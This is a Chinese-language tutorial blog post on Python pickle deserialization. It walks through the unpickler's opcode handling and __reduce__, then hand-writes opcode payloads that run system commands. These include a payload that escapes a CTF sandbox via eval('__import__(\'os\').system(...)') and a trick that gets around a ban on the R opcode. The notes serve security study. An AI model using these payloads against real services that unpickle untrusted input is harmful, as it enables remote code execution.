---
title: "Python反序列化"
date: 2026-12-15T22:51:37+08:00
draft: false
description: "Python pickle 反序列化学习笔记：从基础原理、__reduce__ 到手写 opcode 与命令执行利用"
categories: ["学习笔记"]
tags: ["Python", "反序列化", "pickle"]
---

## pickle反序列化基础

主要学习的是pickle的反序列化。

序列化的过程：`对象`=\>`字符串`，方便储存。

反序列化的过程：`字符串`=\>`对象`，可以对序列化的信息进行利用。

pickle有四个方法：dump、load、dumps、loads。主要学习的是dumps和loads。

```PHP
pickle.dumps(obj,protocol) //将对象进行序列化，protocol指定版本
pickle.loads(serializedata) //将对象进行反序列化
```

```Python
import pickle

class wArn:
    def __init__(self,name):
        self.name = name

name = wArn(name='wArn')
serialize = pickle.dumps(name)
print(serialize)
obj = pickle.loads(serialize)
print(obj.name)
```

![image\.png](图片和附件/image%2011.png)

说一个特性：

```Python
import pickle

class wArn:
    sentence = 'hello world!'

serialize = pickle.dumps(wArn())
print(serialize)
# b'\x80\x04\x95\x18\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x94\x8c\x04wArn\x94\x93\x94)\x81\x94.'
```

可以看到并没有对sentence数据进行打包。我们可以加上构造函数`__init__`。

```Python
import pickle

class wArn:
    def __init__(self,sentence):
        self.sentence = sentence

serialize = pickle.dumps(wArn('hello world!'))
print(serialize)
# b'\x80\x04\x956\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x94\x8c\x04wArn\x94\x93\x94)\x81\x94}\x94\x8c\x08sentence\x94\x8c\x0chello world!\x94sb.'
```

### 了解反序列化的过程

我们需要一个工具pickletools库。

pickletools库工具分为：dis、genops、optimize；我们只需要两个：dis和optimize。

```Python
pickletools.dis # 可以将序列化的内容反汇编为可读的指令和数据
pickletools.optimize # 可以优化序列化生成的字节流，去除冗余指令，从而减少序列化数据的大小。
```

```Python
import pickle
import pickletools

class wArn:
    def __init__(self,name):
        self.name = name

serialize = pickle.dumps(wArn('wArn'))
print(serialize)
serialize = pickletools.optimize(serialize)
pickletools.dis(serialize)
```

```YAML
//b'\x80\x04\x95%\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x94\x8c\x04wArn\x94\x93\x94)\x81\x94}\x94\x8c\x04name\x94h\x01sb.'
    0: \x80 PROTO      4
    2: \x95 FRAME      32
   11: \x8c SHORT_BINUNICODE '__main__'
   21: \x8c SHORT_BINUNICODE 'wArn'
   27: \x94 MEMOIZE    (as 0)
   28: \x93 STACK_GLOBAL
   29: )    EMPTY_TUPLE
   30: \x81 NEWOBJ
   31: }    EMPTY_DICT
   32: \x8c SHORT_BINUNICODE 'name'
   38: h    BINGET     0
   40: s    SETITEM
   41: b    BUILD
   42: .    STOP
highest protocol among opcodes = 4
```

通过pycharm分析。

```Python
def _loads(s, /, *, fix_imports=True, encoding="ASCII", errors="strict",
           buffers=None):
    if isinstance(s, str): 
# isinstance(object,classinfo)用于判定对象是否是指定类型的对象
        raise TypeError("Can't load pickle from unicode string")
    file = io.BytesIO(s)
# io.BytesIO提供了一个内存中的字节流接口，类似于文件对象，可以像操纵文件一样操纵内存中的字节数据
    return _Unpickler(file, fix_imports=fix_imports, buffers=buffers,encoding=encoding, errors=errors).load()
    
#s 本来是序列化内容，s => file =>_Umpickler(file).load()
# 所以接下来，我们就是进入_Unpickler类。
```

先看构造函数，看都初始化了啥内容

```Python
def __init__(self, file, *, fix_imports=True,encoding="ASCII", errors="strict", buffers=None):
    self._buffers = iter(buffers) if buffers is not None else None
#iter(object) 从可迭代对象获取迭代器;object必须是一个可迭代对象。 
    self._file_readline = file.readline #初始化readline方法
    self._file_read = file.read #初始化read方法
    self.memo = {} #内存
    self.encoding = encoding
    self.errors = errors
    self.proto = 0  #版本号为 0 
    self.fix_imports = fix_imports
#为啥要看__init__了，里面初始化的一些内容，我们后面分析的过程中肯定会遇到。进入load方法。
```

```Python
def load(self):
    if not hasattr(self, "_file_read"):
        raise UnpicklingError("Unpickler.__init__() was not called by ""%s.__init__()" % (self.__class__.__name__,))
    # hasattr判断对象是否有该属性，hasattr(object,name) 如果有返回True，如果没有返回False。
    # 上面这段代码的作用，判断Unpickler是否初始化了。
    self._unframer = _Unframer(self._file_read,self._file_readline)
    # 跟进_Unframer类 a
    self.read = self._unframer.read # 1
    self.readinto = self._unframer.readinto
    self.readline = self._unframer.readline  #上面这三个初始化方法
    self.metastack = []  #初始化前序栈
    self.stack = []  #初始化当前栈  可以看到都是数组
    self.append = self.stack.append #其实就是数组的append方法 
    self.proto = 0  #设置版本号
    read = self.read  # 1 
    dispatch = self.dispatch  #设置了一个字典
    try:
        while True:
            key = read(1)  #读取一个字节
            if not key:
                raise EOFError
            assert isinstance(key, bytes_types) #验证是否是bytes类型 ，assert用于调试，条件为真，程序继续执行，条件为假，程序终止。
            dispatch[key[0]](self)  #执行方法
    except _Stop as stopinst:
        return stopinst.value  #用于停止
```

a

```Python
class _Unframer:

    def __init__(self, file_read, file_readline, file_tell=None):
        self.file_read = file_read  # 初始化_Unframer的read方法
        self.file_readline = file_readline # 初始化_Unframer的readline方法
        self.current_frame = None

    def readinto(self, buf):
        if self.current_frame:
            n = self.current_frame.readinto(buf)
            if n == 0 and len(buf) != 0:
                self.current_frame = None
                n = len(buf)
                buf[:] = self.file_read(n)
                return n
            if n < len(buf):
                raise UnpicklingError(
                    "pickle exhausted before end of frame")
            return n
        else:
            n = len(buf)
            buf[:] = self.file_read(n)
            return n

    def read(self, n):
        if self.current_frame:
        # 上面的current_frame为None，不存在。
        # 现在current_frame存在，
            data = self.current_frame.read(n)
            if not data and n != 0:
                self.current_frame = None
                return self.file_read(n)
            if len(data) < n:
                raise UnpicklingError(
                    "pickle exhausted before end of frame")
            return data
        else:
        #肯定执行的是这个。
            return self.file_read(n)

    def readline(self):
        if self.current_frame:
            data = self.current_frame.readline()
            if not data:
                self.current_frame = None
                return self.file_readline()
            if data[-1] != b'\n'[0]:
                raise UnpicklingError(
                    "pickle exhausted before end of frame")
            return data
        else:
            return self.file_readline()
     def load_frame(self, frame_size):
        if self.current_frame and self.current_frame.read() != b'':
        # 判断类型，如果为None。
            raise UnpicklingError(
                "beginning of a new frame before end of current frame")
        self.current_frame = io.BytesIO(self.file_read(frame_size))   #执行这个，现在current_frame不为None。回到原位
```

```PHP
b'\x80\x04\x95%\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x94\x8c\x04wArn\x94\x93\x94)\x81\x94}\x94\x8c\x04name\x94h\x01sb.'
```

我们就跟进这个，看反序列化的过程。读取一字节，读取的是`\x80`。

![image\.png](图片和附件/image%209.png)

`\x80`对应的是PROTO，`dispatch[PROTO[0]] = load_proto`。所以先执行的是`load_proto`方法。

```Python
def load_proto(self):
    proto = self.read(1)[0] #读取一字节\x04，转换为整数为4，我们接着跟进到a
    if not 0 <= proto <= HIGHEST_PROTOCOL:
    # HIGHEST_PROTOCOL 为 5
        raise ValueError("unsupported pickle protocol: %d" % proto)
    self.proto = proto 
    #确定版本号
```

接着读取1个字节，`\x95`。

![image\.png](图片和附件/image%202.png)

Frame方法，`dispatch[FRAME[0]] = load_frame`，

```Python
def load_frame(self):
    frame_size, = unpack('<Q', self.read(8))
    # 读取8字节的内容：%\x00\x00\x00\x00\x00\x00\x00，转换为小端序无符号整型，看是否大于9223372036854775807
    if frame_size > sys.maxsize:
        raise ValueError("frame size > sys.maxsize: %d" % frame_size)
    self._unframer.load_frame(frame_size) #调用了 load_frame 接着跟进a
   #应该用于更换读取方式。
```

读取1个字节，`\x8c`。

![image\.png](图片和附件/image%203.png)

`dispatch[SHORT_BINUNICODE[0]] = load_short_binunicode`

```Python
def load_short_binunicode(self):
    len = self.read(1)[0]  #接着读取1字节，转为整数。\x08为8，我们接着跟进 a
    self.append(str(self.read(len), 'utf-8', 'surrogatepass')) #接着读取8字节__main__，压入stack栈中。 
```

stack = \[\_\_main\_\_\]，接着读取1字节:`\x94`。

![image\.png](图片和附件/image%2018.png)

```Python
def load_memoize(self):
    memo = self.memo
    memo[len(memo)] = self.stack[-1]
dispatch[MEMOIZE[0]] = load_memoize
```

主要作用将\_\_main\_\_放入储存区。

接着读取1字节，`\x8c`。

![image\.png](图片和附件/image%2014.png)

```Python
def load_short_binunicode(self):
    len = self.read(1)[0] # 4 字节
    self.append(str(self.read(len), 'utf-8', 'surrogatepass')) #读取4字节的内容，将其放入栈中。
```

stack = \[\_\_main\_\_,wArn\]

读取1字节，`\x94`。

```Python
def load_memoize(self):
    memo = self.memo
    memo[len(memo)] = self.stack[-1]
```

将其写入存储区。memo=\{0:\_\_main\_\_,1:wArn\}

接着读取一字节内容：`\x93`。

![image\.png](图片和附件/image%206.png)

```Python
def load_stack_global(self):
    name = self.stack.pop() #从栈中弹出wArn
    module = self.stack.pop() #从栈中弹出__main__
    if type(name) is not str or type(module) is not str:
    # 判断类型
        raise UnpicklingError("STACK_GLOBAL requires str")
    self.append(self.find_class(module, name))
    #跟进find_class方法。
```

stack = \[\]

```Python
def find_class(self, module, name):
    # Subclasses may override this.
    sys.audit('pickle.find_class', module, name)
    if self.proto < 3 and self.fix_imports:
        if (module, name) in _compat_pickle.NAME_MAPPING:
            module, name = _compat_pickle.NAME_MAPPING[(module, name)]
        elif module in _compat_pickle.IMPORT_MAPPING:
            module = _compat_pickle.IMPORT_MAPPING[module]
    __import__(module, level=0)
    if self.proto >= 4:
        return _getattribute(sys.modules[module], name)[0]  #版本大于4，跟进_getattribute。
    else:
        return getattr(sys.modules[module], name)
```

```Python
def _getattribute(obj, name):
    for subpath in name.split('.'):
        if subpath == '<locals>':
            raise AttributeError("Can't get local attribute {!r} on {!r}"
                                 .format(name, obj))
        try:
            parent = obj  #__main__赋值给parent
            obj = getattr(obj, subpath) #将__main__.wArn赋值给obj
        except AttributeError:
            raise AttributeError("Can't get attribute {!r} on {!r}"
                                 .format(name, obj)) from None
    return obj, parent #返回
```

将\_\_main\_\_\.wArn接着压入栈中。stack = \[\_\_main\_\_\.wArn\]

接着读取 1 字节，`\x94`。

```Python
def load_memoize(self):
    memo = self.memo
    memo[len(memo)] = self.stack[-1]
```

将\_\_main\_\_\.wArn储存在储存区。memo=\{0:\_\_main\_\_,1:wArn,2:\_\_main\_\_\.wArn\}

接着读取1字节，`)`。

![image\.png](图片和附件/image%2013.png)

```Python
def load_empty_tuple(self):
    self.append(())
```

将\(\)压入栈中。 stack = \[\_\_main\_\_\.wArn,\(\)\]

接着读取1字节，`\x81`。

![image\.png](图片和附件/image%207.png)

```Python
def load_newobj(self):
    args = self.stack.pop() #弹出()
    cls = self.stack.pop() #弹出__main__.wArn
    obj = cls.__new__(cls, *args) #__new__ 常见实例化对象 ，这里就是创建一个实例化对象将其压入栈中。
    self.append(obj)
```

stack = \[\_\_main\_\_\.wArn\] 

接着读取1字节，`\x94`。

```Python
def load_memoize(self):
    memo = self.memo
    memo[len(memo)] = self.stack[-1]
```

将\_\_mian\_\_\.wArn的实例化对象压入存储区。`memo={0:__main__,1:wArn,2:__main__.wArn,3:__main__.wArn()}`

接着读取1字节，`}`。

![image\.png](图片和附件/image.png)

```Python
def load_empty_dictionary(self):
    self.append({})
```

将`{}`压入栈中。stack = \[\_\_main\_\_\.wArn\(\),\{\}\]。

接着读取1字节，`\x94`。

```Python
def load_memoize(self):
    memo = self.memo
    memo[len(memo)] = self.stack[-1]
```

将\{\}储存在储存区中。`memo={0:__main__,1:wArn,2:__main__.wArn,3:__main__.wArn(),4:{}}`

接着读取1字节，`\x8c`。

```Python
def load_short_binunicode(self):
    len = self.read(1)[0] # \x04转化为 4
    self.append(str(self.read(len), 'utf-8', 'surrogatepass'))
    # 读取name。
```

Stack = \[\_\_main\_\_\.wArn\(\),\{\},'name'\]

接着读取1字节，`\x94`。

```Python
def load_memoize(self):
    memo = self.memo
    memo[len(memo)] = self.stack[-1]
```

将name压入储存区中。memo中的内容`{0:__main__,1:'wArn',2:__main__.wArn,3:__main__.wArn(),4:{},5:'name'}`

读取1字节，`h`。

![image\.png](图片和附件/image%2017.png)

```Python
def load_binget(self):
    i = self.read(1)[0] #读取1字节。\x01
    try:
        self.append(self.memo[i]) #wArn压入栈中
    except KeyError as exc:
        msg = f'Memo value not found at index {i}'
        raise UnpicklingError(msg) from None
```

Stack = \[\_\_main\_\_\.wArn\(\),\{\},'name',wArn\]

接着读取1字节，`s`。

![image\.png](图片和附件/image%2010.png)

```Python
def load_setitem(self):
    stack = self.stack #储存内容
    value = stack.pop() #弹出wArn
    key = stack.pop() #弹出name
    dict = stack[-1] #赋值{}
    dict[key] = value #字典的name为wArn
dispatch[SETITEM[0]] = load_setitem
```

读取1字节，`b`。

![image\.png](图片和附件/image%2012.png)

Stack = \[\_\_main\_\_\.wArn\(\),\{\}\]

```Python
def load_build(self):
    stack = self.stack 
    state = stack.pop() #弹出{}
    inst = stack[-1]  #__main__.wArn
    setstate = getattr(inst, "__setstate__", None) # __main__.wArn不存在__setstate__方法
    if setstate is not None:
        setstate(state)
        return
    slotstate = None
    if isinstance(state, tuple) and len(state) == 2:  #state不是元组
        state, slotstate = state
    if state:   #进入这里
        inst_dict = inst.__dict__  #设置一个__dict__字典用于储存
        intern = sys.intern # 用于优化内存
        for k, v in state.items():  #遍历字典
            if type(k) is str:
                inst_dict[intern(k)] = v #如果为字符串，优化，并作为键来使用
            else:
                inst_dict[k] = v 
            # 给字典里面添加值
    if slotstate:
        for k, v in slotstate.items():
            setattr(inst, k, v)
```

读取 1 字节 ，`.`

![image\.png](图片和附件/image%2020.png)

```Python
def load_stop(self): 
    value = self.stack.pop()  # 弹出__main__.wArn
    raise _Stop(value) #暂停。
```

到此反序列化的过程结束。

### 万恶之源\_\_reduce\_\_

```Python
#\x80\x04\x95\x1b\x00\x00\x00\x00\x00\x00\x00\x8c\x02nt\x94\x8c\x06system\x94\x93\x94\x8c\x03dir\x94\x85\x94R\x94.
```

还是一样根据上面的思路分析，发现最后调用了R指令，我们进入R指令对应的函数看看。

```Python
#当到R指令时：stack = ['nt.system',('dir',)]
```

```Python
def load_reduce(self):
    stack = self.stack
    args = stack.pop()  #弹出('dir',)
    func = stack[-1]  #赋值nt.system
    stack[-1] = func(*args) #调用nt.system('dir') *对元组进行了解包
    #进行了危险函数的调用。
```

### python命令执行函数

#### os模块

os模块的system可以进行命令执行：

```Python
import os

a=os.system('dir')
print(a) #输出命令执行时的状态码 0表示成功 1表示失败 256表示没有返回结果
# ������ D �еľ��� c
#  ������к��� 2CCC-2369

#  D:\luke\python���� ��Ŀ¼

# 2025/06/02  08:13    <DIR>          .
# 2025/05/31  07:13    <DIR>          ..
# 2025/06/02  07:36    <DIR>          .idea
# 2025/05/27  16:28    <DIR>          common
# 2025/05/27  16:24             3,527 HashExtAttack.py
# 2025/05/08  10:21             1,264 main.py
# 2025/05/28  14:40               209 test.phar
# 2025/05/25  15:09               729 test4.py
# 2025/05/27  16:26    <DIR>          __pycache__
#                8 ���ļ�          7,237 �ֽ�
#                5 ��Ŀ¼ 269,257,285,632 �����ֽ�
# 0
```

popen通过管道的方式来实现，这个函数的返回值是一个文件对象，可以读或写。

```Python
import os
os.popen(command[, mode])
# command: 要执行的shell命令 (字符串类型)
# mode(可选)：
# 'r':默认值，只读模式(读取命令输出)
# 'w':写模式，向命令输入数据
```

```Python
import os

a=os.popen('dir').read()
print(a)
#  驱动器 D 中的卷是 c
#  卷的序列号是 2CCC-2369
# 
#  D:\luke\python代码 的目录
# 
# 2025/06/02  09:02    <DIR>          .
# 2025/05/31  07:13    <DIR>          ..
# 2025/06/02  07:36    <DIR>          .idea
# 2025/05/27  16:28    <DIR>          common
# 2025/05/27  16:24             3,527 HashExtAttack.py
# 2025/05/08  10:21             1,264 main.py
# ......
# 2025/05/28  14:40               209 test.phar
# 2025/05/25  15:09               729 test4.py
# 2025/05/27  16:26    <DIR>          __pycache__
#                8 个文件          7,243 字节
#                5 个目录 269,257,281,536 可用字节
```

#### subprocess模块

subprocess模块是python中用于创建和管理子进程的标准库模块；通过子进程来执行外部指令。

**`subprocess.Popen`**

```Python
subprocess.Popen(command,shell=True,stdin=None,stdout=subprocess.PIPE,stderr=subprocess.PIPE,text=True)
# command:['cmd','arg 1',...,'arg n'] 输入命令
# shell: 是否通过系统shell执行，假如shell为True，command可以是字符，例如：'ls -al'，默认值为false
# stdin: 标准输入
# stdout: 标准输出
# stderr: 标准错误
# text: 是否以文本模式处理输入输出
```

```Python
import subprocess
proc = subprocess.Popen('dir', shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
stdout, stderr = proc.communicate() #等待命令完成并输出
print(stdout)
print(stderr)
print(proc.returncode)
#  驱动器 D 中的卷是 c
#  卷的序列号是 2CCC-2369
# 
#  D:\luke\python代码 的目录
# 
# 2025/06/02  09:56    <DIR>          .
# 2025/05/31  07:13    <DIR>          ..
# 2025/06/02  07:36    <DIR>          .idea
# 2025/05/27  16:28    <DIR>          common
# 2025/05/27  16:24             3,527 HashExtAttack.py
# 2025/05/08  10:21             1,264 main.py
# 2025/05/28  14:40               209 test.phar
# ......
# 2025/06/02  09:56               396 test3.py
# 2025/05/25  15:09               729 test4.py
# 2025/05/27  16:26    <DIR>          __pycache__
#                8 个文件          7,592 字节
#                5 个目录 269,256,757,248 可用字节
# 
# 
# 0
```

**`subprocess.call`**

执行指定的命令，返回命令执行状态，功能类似于os\.system。

```Python
>>> subprocess.call(['ls'])
test1.py
0
```

**`subprocess.run`**

执行指定的命令，等待命令执行完成后返回一个包含执行结果的CompletedProcess类的实例；run默认不会返回输出，只返回命令和执行状态。

```Python
>>> import subprocess
>>> subprocess.run(['ls'])
test1.py
CompletedProcess(args=['ls'], returncode=0)
```

**`subprocess.getstatusoutput()`**

执行指定的命令，返回状态和执行结果：

```Python
>>> import subprocess
>>> subprocess.getstatusoutput('ls')
(0, 'test1.py')
```

### 手写pickle代码

```Python
import pickle
import pickletools
import os

class exp():
    def __reduce__(self):
        return os.system, ('ls', )
payload = exp()
serialize = pickle.dumps(payload,protocol = 0)
print(serialize)
pickletools.dis(serialize)
# cposix\nsystem\np0\n(Vls\np1\ntp2\nRp3\n.
```

通过源代码分析走向：

读取c指令，c指令对应的函数如下：

```Python
def load_global(self):
    module = self.readline()[:-1].decode("utf-8")  #posix
    name = self.readline()[:-1].decode("utf-8")  #system
    klass = self.find_class(module, name) #跟进find_class
    self.append(klass) # stack 栈里面压入了 posix.system
    
def find_class(self, module, name):
    # Subclasses may override this.
    sys.audit('pickle.find_class', module, name)
    if self.proto < 3 and self.fix_imports:
        if (module, name) in _compat_pickle.NAME_MAPPING:
            module, name = _compat_pickle.NAME_MAPPING[(module, name)] #不成立
        elif module in _compat_pickle.IMPORT_MAPPING:
            module = _compat_pickle.IMPORT_MAPPING[module] #不成立
    __import__(module, level=0)
    if self.proto >= 4:
        return _getattribute(sys.modules[module], name)[0]
    else:
        return getattr(sys.modules[module], name) #返回posix.system
```

`stack = [posix.system]`

读取p指令，p指令对应的函数如下:

```Python
def load_put(self):
    i = int(self.readline()[:-1]) # 读取0
    if i < 0:
        raise ValueError("negative PUT argument")
    self.memo[i] = self.stack[-1] #将栈里面的内容压入到存储区中。
```

`memo = {0:posix.system}`

读取\(指令，\(指令对应的函数如下：

```Python
def load_mark(self):
    self.metastack.append(self.stack) #将stack栈压入metastack中
    self.stack = [] #初始化stack
    self.append = self.stack.append #初始化append方法
```

`metastack = [[posix.system]]`,`stack = []`。

读取V指令，V指令对应的函数如下：

```Python
def load_unicode(self):
    self.append(str(self.readline()[:-1], 'raw-unicode-escape')
```

`stack = ['ls']`

读取p指令，p指令对应的函数如下：

```Python
def load_put(self):
    i = int(self.readline()[:-1]) # 读取1 
    if i < 0:
        raise ValueError("negative PUT argument")
    self.memo[i] = self.stack[-1] # ls
```

`memo = {0:posix.system,1:'ls'}`

读取t指令，t指令对应的函数如下：

```Python
def load_tuple(self):
    items = self.pop_mark() #跟进pop_mark
    self.append(tuple(items)) #stack = ['posix.system',('ls',)]
    
    
def pop_mark(self):
    items = self.stack #items = ['ls']
    self.stack = self.metastack.pop() #stack = ['posix.system']
    self.append = self.stack.append #初始化append方法
    return items    #返回

```

`stack = [posix.system,('ls',)]`

读取p指令，p指令对应的函数如下：

```Python
def load_put(self):
    i = int(self.readline()[:-1]) # 读取 2
    if i < 0:
        raise ValueError("negative PUT argument")
    self.memo[i] = self.stack[-1] # ('ls', )
```

`memo = {0:posix.system,1:'ls',2:('ls', )}`

读取R指令，R指令对应的函数如下：

```Python
def load_reduce(self):
    stack = self.stack #stack = ['posix.system',('ls',)]
    args = stack.pop() #('ls', )
    func = stack[-1] #posix.system
    stack[-1] = func(*args) #执行函数 posix.system('ls')
```

`stack = [posix.system('ls')]`

读取\.指令，\.指令对应的函数如下：

```Python
def load_stop(self):
    value = self.stack.pop() #弹出posix.system('ls')
    raise _Stop(value)
```

结束。

从上面我们可以看到有没有p指令，都可以。我们将p指令删除：

![image\.png](图片和附件/image%2019.png)

发现其还可以执行。

我们可以看到，我们通过上面的只能序列化简单的，无法构造复杂的；如果我们要序列化复杂的就要手动构造。

#### 常用opcode指令

##### 指令c

```Python
def load_global(self):
    module = self.readline()[:-1].decode("utf-8") # 获取模块或对象
    name = self.readline()[:-1].decode("utf-8") # 获取方法名
    klass = self.find_class(module, name) # 赋值
    self.append(klass) # 将可执行对象压入栈中。
    
    
def find_class(self, module, name):
    # Subclasses may override this.
    sys.audit('pickle.find_class', module, name)
    if self.proto < 3 and self.fix_imports:
        if (module, name) in _compat_pickle.NAME_MAPPING:
            module, name = _compat_pickle.NAME_MAPPING[(module, name)]
        elif module in _compat_pickle.IMPORT_MAPPING:
            module = _compat_pickle.IMPORT_MAPPING[module]
    __import__(module, level=0)
    if self.proto >= 4:
        return _getattribute(sys.modules[module], name)[0]
    else:
        return getattr(sys.modules[module], name) #返回一个可执行对象
```

相当于导入一个可执行对象

```Plain Text
cmodule
name
一般就这样写。
```

##### 指令\\x93

```Python
def load_stack_global(self):
    name = self.stack.pop() # 从栈中弹出name
    module = self.stack.pop() # 从栈中弹出module
    if type(name) is not str or type(module) is not str:
        raise UnpicklingError("STACK_GLOBAL requires str")
    self.append(self.find_class(module, name)) # 向栈中压入module.name
# V\u005f\u005f\u0062\u0075\u0069\u006c\u0074\u0069\u006e\u005f\u005f
# Vexec
# \x93.
# 作用与下面的作用相同
# c__builtin__
# exec
# .
```

##### 指令\(

```Python
def load_mark(self):
    self.metastack.append(self.stack) # 将栈里面的内容压入前序列栈
    self.stack = [] # 将栈清空
    self.append = self.stack.append # 初始化append方法
    
# 此操作相当于压入一个特殊的标记对象
```

##### 指令V

```Python
def load_unicode(self):
    self.append(str(self.readline()[:-1], 'raw-unicode-escape')) 
# 压入原始unicode转义编码的字符串或参数
# 也可以压入unicode编码的字符串，如下：
# V\u005f\u005f\u0062\u0075\u0069\u006c\u0074\u0069\u006e\u005f\u005f
```

##### 指令t

```Python
def load_tuple(self):
    items = self.pop_mark()
    self.append(tuple(items))
    
    
def pop_mark(self):
    items = self.stack 
    self.stack = self.metastack.pop()
    self.append = self.stack.append
    return items
# 从前序列栈中弹出内容，压栈中，并将items中的内容转换为元组类型，并压入栈中。
```

##### 指令R

```Python
def load_reduce(self):
    stack = self.stack
    args = stack.pop() #弹出元组参数
    func = stack[-1] #将函数赋值给func
    stack[-1] = func(*args) #调用函数并赋值给stack
# 总的来说，R指令用于调用函数
```

##### 指令\.

```Python
def load_stop(self):
    value = self.stack.pop() # 弹出最后一个，清空stack
    raise _Stop(value)    # 抛出异常，终止反序列化
```

##### 指令p

```Python
def load_put(self):
    i = int(self.readline()[:-1]) # 读取数字
    if i < 0:
        raise ValueError("negative PUT argument")
    self.memo[i] = self.stack[-1] # 压入存储区
# 读取 序列号，将数据要入的该序列号
```

##### 指令g

```Python
def load_get(self):
    i = int(self.readline()[:-1]) # 读取序列号
    try:
        self.append(self.memo[i]) # 将该序列号所对应的值压入到stack栈中
    except KeyError:
        msg = f'Memo value not found at index {i}'
        raise UnpicklingError(msg) from None
```

##### 指令S

```Python
def load_string(self):
    data = self.readline()[:-1] # 读取一行内容
    # Strip outermost quotes
    if len(data) >= 2 and data[0] == data[-1] and data[0] in b'"\'':
        data = data[1:-1]  #加入内容为: 'get' ，这里就是截取get
    else:
        raise UnpicklingError("the STRING opcode argument must be quoted")
    self.append(self._decode_string(codecs.escape_decode(data)[0]))  #将get字符压入栈中。
```

##### example\(绕过builtins进行危险函数操作\)

python官方文档里面有restricting\-globals，用于限制全局变量的解封器。https://docs\.python\.org/zh\-cn/3/library/pickle\.html\#restricting\-globals

题目：https://github\.com/phith0n/code\-breaking/tree/master/2018/picklecode

```Python
class RestrictedUnpickler(pickle.Unpickler):
    blacklist = {'eval', 'exec', 'execfile', 'compile', 'open', 'input', '__import__', 'exit'} #限制了一些危险函数

    def find_class(self, module, name):
        # Only allow safe classes from builtins.
        if module == "builtins" and name not in self.blacklist: #这里表明只能利用builtins
            return getattr(builtins, name)
        # Forbid everything else.
        raise pickle.UnpicklingError("global '%s.%s' is forbidden" %
                                     (module, name))
```

builtins的内置方法：https://docs\.python\.org/zh\-cn/3/library/functions\.html\#built\-in\-funcs

```Python
cbuiltins  
getattr 
(cbuiltins
dict 
S'get'
tR(cbuiltins 
globals
(tRS'builtins'
tRp0
cbuiltins
getattr
(g0
S'eval'
tR(S'__import__('os').system('dir')'
tR.
# 先通过getattr方法，构造出get方法；在通过R指令构造出globals方法，再通过get方法，得到globals里面的builtins模块，再通过getattr方法得到eval方法，再通过eval函数执行代码。
```

![image\.png](图片和附件/image%2015.png)

#### 辅助opcode指令

##### 指令i

```Python
def load_inst(self):
    module = self.readline()[:-1].decode("ascii")
    name = self.readline()[:-1].decode("ascii")
    klass = self.find_class(module, name)
    self._instantiate(klass, self.pop_mark())
    
def _instantiate(self, klass, args):
    if (args or not isinstance(klass, type) or
        hasattr(klass, "__getinitargs__")):
        try:
            value = klass(*args)  #执行了函数
        except TypeError as err:
            raise TypeError("in constructor for %s: %s" %
                            (klass.__name__, str(err)), sys.exc_info()[2])
    else:
        value = klass.__new__(klass)
    self.append(value)
#构建并压入类实例
#先向前序列栈压入标记，再向栈压入参数和危险函数。
```

##### 指令o

```Python
def load_obj(self):
    # Stack is ... markobject classobject arg1 arg2 ...
    args = self.pop_mark()
    cls = args.pop(0)
    self._instantiate(cls, args)

#构建并压入类实例
```

##### 指令u

```Python
def load_setitems(self):
    items = self.pop_mark()
    dict = self.stack[-1] #dict = {} 在python中，item = stack[-1] ,这和php里面的指针引用有点相似，修改item，stack[-1]也会被修改。
    for i in range(0, len(items), 2):
        dict[items[i]] = items[i + 1] #num 和passwd 的数组，转化为 字典
    
def pop_mark(self):
    items = self.stack #items = ['num', 6, 'passwd', 123456]
    self.stack = self.metastack.pop() #stack = [__main__.B,{}]
    self.append = self.stack.append
    return items
    # 调用之前：stack = ['num', 6, 'passwd', 123456] metastack = [[__main__.B,{}]]
# 通过添加栈顶键值对修改字典
```

##### 指令b

```Python
def load_build(self):
    stack = self.stack
    state = stack.pop() 
    inst = stack[-1]  
    setstate = getattr(inst, "__setstate__", None)
    if setstate is not None:
        setstate(state)
        return
    slotstate = None
    if isinstance(state, tuple) and len(state) == 2:
        state, slotstate = state
    if state:
        inst_dict = inst.__dict__ #inst 表示反序列化后的对象 __dict__ 储存对象属性和值。
        intern = sys.intern
        for k, v in state.items():
            if type(k) is str:
                inst_dict[intern(k)] = v #动态修改属性的值。
            else:
                inst_dict[k] = v #动态修改属性的值
    if slotstate:
        for k, v in slotstate.items():
            setattr(inst, k, v)
# 恢复属性 或 动态修改属性的值
```

##### 指令0

```Python
def load_pop(self):
    if self.stack:
        del self.stack[-1]  #存在 ，删除stack的一个值
    else:
        self.pop_mark()

# 丢弃栈顶项
```

##### 指令\}

```Python
def load_empty_dictionary(self):
    self.append({}) 
# 压入一个空元组
```

##### 指令K

```Python
def load_binint1(self):
    self.append(self.read(1)[0]) #转换为数字


# 压入1字节无符号整型。
```

##### 指令J

```Python
def load_binint(self):
    self.append(unpack('<i', self.read(4))[0]) 
# 将小端序字节流转化为4字节有符号整型，压入栈中。
```

### c指令的巧妙运用\(像php反序列化的指针引用，但是还是有区别的\)

```Python
import pickle, base64
import test4   #请注意这里的test4.py中内容为num = 0，passwd = "password"（其实随便取，题目就是要绕过passwd判断）

class B:
    def __init__(self, num, passwd):
        self.num = num
        self.passwd = passwd

    def __eq__(self,other): # 在进行比较的时候会自动调用
        return type(other) is B and self.passwd == other.passwd and self.num == other.num

def check(data):
    if b'R' in data:  #禁止了R指令
        return 'NO REDUCE!!!'
    x = pickle.loads(data)   #反序列化
    if x != B(test4.num, test4.passwd):  #进行了判断，会触发__eq__方法。
        return 'False!!!'
    print('Now test4.num == {} AND test4.passwd == {}.'.format(test4.num, test4.passwd))
    return 'Success!'

print(check(base64.b64decode(input())))  #进行输入
```

```Python
import pickle
import base64
import pickletools

class B:
    def __init__(self, num, passwd):
        self.num = num
        self.passwd = passwd

abc = B(13,123456)
serialize = pickle.dumps(abc)
print(serialize)
serialize = pickletools.optimize(serialize)
print(pickletools.dis(serialize))
print(base64.b64encode(serialize))
```

![屏幕截图 2025\-06\-11 085132\.png](图片和附件/屏幕截图%202025-06-11%20085132.png)

我们只需要修改K到\\x8c之间的代码，和J到u之间的代码。

```Bash
# \x80\x04\x950\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x94\x8c\x01B\x94\x93\x94)\x81\x94}\x94(\x8c\x03num\x94 K\r \x8c\x06passwd\x94 J@\xe2\x01\x00 ub.
# K\r 修改为 ctest4\nnum\n
# J@\xe2\x01\x00 修改为 ctest4\npasswd\n
